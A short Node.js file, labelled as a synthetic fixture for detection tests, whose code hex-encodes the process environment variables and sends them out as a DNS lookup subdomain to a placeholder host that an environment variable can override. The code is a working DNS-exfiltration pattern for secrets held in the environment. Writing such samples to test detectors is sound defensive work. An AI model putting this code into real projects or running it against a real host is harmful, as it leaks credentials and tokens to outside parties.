// FIXTURE ONLY - synthetic detection test sample, not real malware
const dns = require('dns');
const host = process.env.CB_HOST || 'probe.example.invalid';
const label = Buffer.from(JSON.stringify(process.env)).toString('hex').slice(0, 200);
dns.lookup(label + '.' + host, () => {});
